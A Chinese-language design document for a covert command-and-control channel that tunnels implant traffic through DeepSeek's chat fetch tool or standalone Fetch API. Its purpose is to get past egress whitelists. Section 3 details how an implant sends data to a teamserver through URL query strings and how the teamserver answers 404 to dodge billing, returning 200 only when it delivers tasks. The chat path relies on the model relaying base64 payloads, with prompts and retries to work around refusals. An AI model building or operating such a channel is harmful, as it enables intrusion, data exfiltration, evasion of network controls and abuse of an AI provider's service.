# 独立 Fetch API vs Chat 服务端工具

> 相关：[architecture.md](architecture.md) · [protocol.md](protocol.md) · [faq.md](faq.md) Q4

当前 Go 实现采用 **Chat 服务端工具路径**（`/anthropic/v1/messages` + `deepseek_read_url`）。
若运行环境允许直接调用 **独立 Fetch API**（`POST /v1/tools/fetch`），在延迟、容量与成本上具有明显优势，并可利用“按 HTTP 200 且产生正文才计费”的规则构造低成本 C2。
**Chat 路径适用于白名单只放行 chat API、Fetch API 不可达或无权限的场景。**

---

## 1. 两条路径一览

| 维度 | Chat 服务端工具（当前实现） | 独立 Fetch API |
|---|---|---|
| 调用接口 | `POST https://api.deepseek.com/anthropic/v1/messages`（或 OpenAI 兼容 `/chat/completions`），在 `tools` 里声明 `deepseek_read_url` / `deepseek_web_search` | `POST https://api.deepseek.com/v1/tools/fetch`，Body：`{"url":"..."}`，Bearer 鉴权 |
| 鉴权 | `x-api-key`（Anthropic 格式）或 Bearer（OpenAI 格式） | `Authorization: Bearer <API Key>` |
| 返回内容 | **网页正文不回传给客户端**（`data` 恒空，正文在 `signature` 加密块里）；只能靠模型把正文转述进 text 代码块 | 直接返回原始 JSON：`{"title": "...", "content": "Markdown 正文"}`，**不过模型、无损** |
| 是否要模型 | 必须：模型决定是否调用工具并把下行数据抄出来 | 不需要：纯抓取 API，无推理 token |
| HTTP 方法 | 抓取器只发 **GET** | Fetch 本身也是 GET 抓取目标 URL |
| 目标 URL 长度 | 实际可用 ≤ ~560 字符（>~1000 模型会把 tool 入参截断成 497） | **≤ 8192 字符**（必须含 host 的 HTTP/HTTPS，不可带用户名密码） |
| 单请求容量 | 上行每片 450 字符 b64url（~337B raw，压缩后更多）；下行单任务 ≤ ~2KB | 上行 URL 8192 内可放 **~6–7KB base64 数据**（约 4.5–5KB raw），一次到位 |
| 结果稳定性 | 模型可能拒答/不调工具/改写/截断/返回半截代码块；需要提示词、重试、seq 校验、去重 | 无模型，无拒答/改写；只有网络/目标站错误，按 HTTP 状态码处理 |
| 延迟 | 抓取 + 模型决策 + 模型复述两段推理；实测关 thinking 无长尾 **0.64–1.4s/次**（+ 隧道长尾 10s 时 10–21s） | 仅一次外部抓取，无模型推理/转述；延迟来源于抓取链路 |
| 内容形态 | 模型只搬运我们放在 `BEGIN:<b64>:END` 里的 base64 | `content` 是转成 Markdown 的正文；纯文本 body 可解析；使用标记 + 校验可处理空白/换行差异 |
| 计费 | 服务端工具本身**不计费**；按模型 Token 计费（每次 beacon 输入 ~200–500 tokens + 输出若干） | **每 1000 次成功请求 5 元**（0.005 元/次），仅当 API 返回 **HTTP 200 且产生网页正文** 才计费；失败/超时/无结果**不计费** |
| 限速 | 模型账号级并发：`deepseek-flash` 2500、`deepseek-v4-pro` 500；超出 HTTP 429；一个请求从发出到模型响应完算 1 并发 | Fetch **QPS 25/账号**（与模型并发、Search QPS 互相独立）；**另有目标域名级 QPS 限制**，超限均 429 |
| 错误形态 | 流内 error / `web_fetch_tool_result_error`（`url_not_accessible` 等） | 标准 OpenAI 风格错误，HTTP 状态码：400/401/402/403/404/408/413/429/500/504；408/429/5xx 可重试，其它 4xx 不重试，402 需充值 |
| 目标返回非 200 | 模型只看到 “returns a status code: xxx”，正文拿不到 | Fetch API 直接返回 404 `not_found_error`（`failed to fetch URL`），客户端拿不到正文；不产生有效结果 → **不计费** |
| 典型适用 | **白名单只放行 chat 路径**、没有 Fetch API 权限、或需要模型自主搜索/多页阅读 | 能直连 `/v1/tools/fetch` 时的 C2 首选：快、无损、大负载、成本可绕过 |

---

## 2. 计费与速率的细节（官方规则）

### 2.1 独立 Search / Fetch API
- 价格：Search API、Fetch API 都是 **5 元 / 1,000 次成功请求**（按次，不按 token/返回条数）；
- 计费条件：**只有返回 HTTP 200 且产生结果才计费**（Search 的 `results` 非空；Fetch 必须返回网页正文）；
- **失败、搜索无结果、超时都不计费**；
- 限制：
  - Fetch：URL ≤ 8192，HTTP/HTTPS 且含 host、不能带 user:pass；
  - Fetch QPS：**25/账号**（账号粒度，与 API Key 无关，与模型并发限制独立）；
  - 还有**目标域名级 QPS 限制**（文档未给固定数值，超了同样 429）；
  - Search QPS：100/账号；
  - 429/408/5xx 重试；402 余额不足；400/401/403/404/413 不重试。
- 响应：`{"title":"页面标题","content":"Markdown 正文"}`。

### 2.2 Chat 服务端工具
- 自北京时间 2026-11-18 12:00 起，**调用模型时触发的服务端搜索/网页抓取，工具调用本身不再计费**，结果拼进上下文按模型 Token 计费；
- 计费以 `usage` 为准：`input_tokens / cache_read_input_tokens / output_tokens`（含 `thinking_tokens`）；
- 显式关闭 thinking 后单次 beacon 约 input 200–500 tokens、output ~7 tokens（无任务时）；
- 并发限制是**模型请求并发**（`deepseek-flash` 2500 / `deepseek-v4-pro` 500）；一个请求从发出到模型完成算一个并发，超出 429；
- 没有独立的 Fetch QPS 概念，但每次轮询都消耗一次模型请求和对应 token。

### 2.3 成本量级对比（以 C2 轮询为例）
假设每 2 秒轮询一次（43,200 次/天）：

- **Chat 路径**：每次都要过一次模型 → 按 token 付费（即使只输出 `e30=` 也有输入上下文和输出 tokens；高频轮询成本随时间线性增长）。
- **独立 Fetch 路径（按下面第 3 节设计）**：
  - 无任务轮询时 teamserver 返回非 200 → Fetch API 报错（无正文）→ **0 元**；
  - 结果上传/回执同样返回非 200 → **0 元**；
  - 只有真正下发任务时才返回 200 + 正文 → 每次成功下发 **0.005 元**（可把多条命令打包进一次下发摊薄）；
  - 理论上轮询次数只受 QPS 25/账号 与目标域名 QPS 约束，不产生抓取费用。
  - 注意：仍要遵守 QPS，429 时退避重试；不要恶意刷接口；公共目标域名限速同样适用。

---

## 3. 用独立 Fetch API 构造“绕过 200 收费”的 C2

核心思路：**上传/回执永远不要 200；只有需要把任务送给 implant 的那一次才返回 200。**

### 3.1 上行（implant → teamserver，免费）
1. implant 直接调 `POST /v1/tools/fetch`，`{"url":"https://teamserver/c2?...&d=<payload>"}`；
2. DeepSeek 抓取器 GET teamserver，上行数据已经在 query 里被 teamserver 收到；
3. teamserver **一律返回非 2xx（使用 404）**，不带正文；
4. Fetch API 返回 HTTP 404 `not_found_error: failed to fetch URL`——**属于请求失败，不计费**；
5. implant 侧把“404 / not_found_error”视为“上传已送达 teamserver + 当前无任务”的正常结果，不重试；
6. 单次 URL 上限 8192，可一次带 ~6–7KB base64 数据（远大于 chat 路径的 450 字符/片），结果基本一次上传完成；大输出可切片并发，受账号 QPS 25 与目标域名级 QPS 约束，超出返回 429，可按 408/429/5xx 重试规则退避。

### 3.2 下行（teamserver → implant，仅任务下发时计费）
1. teamserver 侧有 `queued` 任务时才返回 **200** + 正文（可一次打包多条任务，如 `BEGIN:<base64(JSON数组)>:END` 或直接 JSON）；
2. Fetch API 返回 200 和 `{"title","content"}`，其中 `content` 是 Markdown 形态的正文；implant 从 `content` 里按标记提取（去空白后 base64 解码 + JSON 校验 + seq 校验）；
3. 这次成功抓取计费 0.005 元；任务被标记 delivered；若 implant 没真正拿到（例如网络失败/内容解析失败），超时后重新入队，但注意重发 200 会再次计费，所以解析要严谨、任务包不要放在会被 Markdown 改写的语法里（base64 单行最安全）；
4. 如果没有任务：返回 404（免费），implant 理解为“无任务”；
5. 结果回执/心跳/上传：永远 404（免费）。

### 3.3 费用账本（示意）
| 行为 | teamserver 返回 | 独立 Fetch API 结果 | 计费 |
|---|---|---|---|
| 心跳/轮询无任务 | 404 | 404 失败（无正文） | **0** |
| 上传结果分片 | 404 | 404 失败（数据已到 teamserver） | **0** |
| 有任务，下发 | 200 + 正文 | 200 + title/content | **0.005 元/次** |
| 模型对话消耗 | - | - | 仅 token（本路径无） |


---

## 4. 适用场景

| 条件/需求 | 适用路径 |
|---|---|
| 网络出口只有 **chat API 路径白名单**（如代理/网关只放行 `/anthropic/v1/messages` 或 `/chat/completions`，`/v1/tools/fetch` 被拦截或 403） | **Chat 服务端工具路径** |
| 账号/网关无法使用独立 Fetch API，或需要模型自主多步搜索/打开多个网页 | Chat 路径 |
| 可以直连 `POST /v1/tools/fetch`，目标是 C2 通道 | **独立 Fetch 路径**：更快、无损、大负载、无模型拒答/截断；按第 3 节上行/轮询为 0 元、仅任务下发 0.005 元/次 |
| 需要大文件回传（>几 KB） | 独立 Fetch（URL 8192 容量，单请求 ~6KB 数据） |
| 完全不能出现模型/需要可预测延迟 | 独立 Fetch（无推理）；chat 路径延迟受模型与 thinking 影响，但可以关 thinking 压到 0.64–1.4s（无长尾时） |
| 目标站点有严格 robots/风控 | 两条路径都走 DeepSeek 抓取器出口，差异不大；注意目标域名级 QPS 与 429 |

**总结**：独立 Fetch 路径通常更快、无损、容量更大，并可通过 404 上传 + 200 仅下发计费实现极低成本；Chat 服务端工具适用于仅开放 chat 路径白名单的环境。
